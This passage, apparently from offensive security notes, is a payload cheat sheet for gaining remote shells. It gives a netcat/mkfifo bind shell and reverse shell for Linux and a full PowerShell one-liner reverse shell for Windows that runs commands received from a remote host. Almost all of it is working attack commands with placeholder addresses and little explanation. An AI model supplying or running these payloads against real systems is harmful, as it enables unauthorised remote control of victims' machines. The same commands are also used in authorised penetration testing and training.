Most of the times the nc will have disabled the `-e` flag.

### Linux payload

#### Bind shell
LISTENER (victim):
```bash
$ mkfifo /tmp/f; nc -lvnp <PORT> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f
```
We create a named pipe.
We listen from nc, so anything we write will be passed to through the pipe to the /bin/sh.

Then we fulfill the named pipe with the binary for a shell. and it will execute the shell.

#### Reverse shell
Victim:
```bash
$ mkfifo /tmp/f; nc <LOCAL-IP> <PORT> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f
```

### Windows payload
```powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<ip>',<port>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

